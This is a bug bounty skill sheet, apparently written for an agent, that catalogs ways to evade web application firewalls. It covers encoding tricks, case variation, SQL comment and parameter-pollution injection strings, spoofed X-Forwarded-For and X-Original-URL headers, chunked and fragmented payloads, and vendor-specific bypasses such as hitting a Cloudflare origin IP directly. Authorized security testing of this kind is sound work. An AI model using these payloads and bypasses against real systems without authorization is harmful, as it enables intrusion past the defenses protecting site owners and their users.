# WAF/IDS Evasion Techniques for Bug Bounty

Source: intel-opencode (MIT) — adapted for bug bounty WAF/CDN context.
Why: Our hunt-* skills teach payloads, not how to get past defenses that block them.

## When to Apply

- nuclei/sqlmap/nuclei returns 403/WAF-block on all payloads
- Manual payloads get blocked but you believe the vuln exists
- CDN (Cloudflare, Akamai, Fastly) sits in front of the target

## Encoding Bypass

### URL Encoding
```
# Double encoding
%2527 → %27 → '
%253C%252F%2573%2563%2572%2569%2570%2574%253E → </script>

# Unicode normalization
%C0%27 → ' (overlong UTF-8)
%EF%BC%87 → ' (fullwidth apostrophe)
```

### HTML Entity Encoding
```
&#39; → '
&#60; → <
&#x27; → '
```

### Base64 in Parameters
```
# If the app decodes base64 in param
param=PHNjcmlwdD4= → <script>
```

## Case Variation

```
# SQLi
SeLeCt, UNION, UNiOn, uNiOn

# XSS
<ScRiPt>, <SCRIPT>, <sCrIpT>

# Path traversal
..%2f, ..%2F, ..%c0%af, ..%c1%9c
```

## Comment Injection

```
# MySQL
/**/UNION/**/SELECT
/*!50000UNION*/ /*!50000SELECT*/

# MSSQL
UNION/**/SELECT
```

## Parameter Pollution

```
# Send same param twice
id=1&id=1' OR '1'='1
id=1&id=1' AND '1'='1

# Parameter name confusion
page=1&page[]=1
```

## HTTP-Level Evasion

### Header Manipulation
```
# Override origin checks
X-Forwarded-For: 127.0.0.1
X-Real-IP: 127.0.0.1
X-Original-URL: /admin
X-Rewrite-URL: /admin

# Content-Type confusion
Content-Type: application/x-www-form-urlencoded
# vs
Content-Type: multipart/form-data; boundary=----WebKitFormBoundary
```

### HTTP Method Tampering
```
# Try different methods on same endpoint
GET /admin → 403
POST /admin → 200
PUT /admin → 200
TRACE /admin → may reveal headers
```

### Chunked Transfer
```
Transfer-Encoding: chunked

5
admin
0
```

## Payload Fragmentation

```
# Split across multiple params
param1=<scr&param2=ipt>

# Split in cookie
Cookie: data=<scr; path=/ipt>

# JSON value splitting
{"key": "<scri" + "pt>"}
```

## Timing Evasion

```
# Slow requests to avoid rate-based WAF
sleep between requests (2-5 seconds)

# Use --delay flag on nuclei/sqlmap
nuclei -delay 3s
sqlmap --delay=2
```

## Platform-Specific Bypass

### Cloudflare
- Try origin IP directly (bypasses CF WAF)
- Use `cf-clearance` cookies from browser
- IPv6 requests sometimes bypass rules
- HTTP/2 smuggling

### Akamai
- `X-Akamai-Transformed: 9` header
- Path normalization differences
- Query string manipulation

### AWS WAF
- Case sensitivity in rules
- URL-encoding differences
- Chunked encoding

## Verification

After bypass, ALWAYS:
1. Confirm the vuln exists (not just WAF bypass)
2. Document the exact bypass technique
3. Note which WAF/CDN is bypassed
4. Include in report as part of the finding (WAF bypass = higher severity)

## Common Pitfalls

- Don't automate WAF bypass at scale (triggers IP ban)
- Don't use aggressive payloads on production
- WAF bypass alone is NOT a finding — must show impact
- Document bypass for the report, don't just use it silently
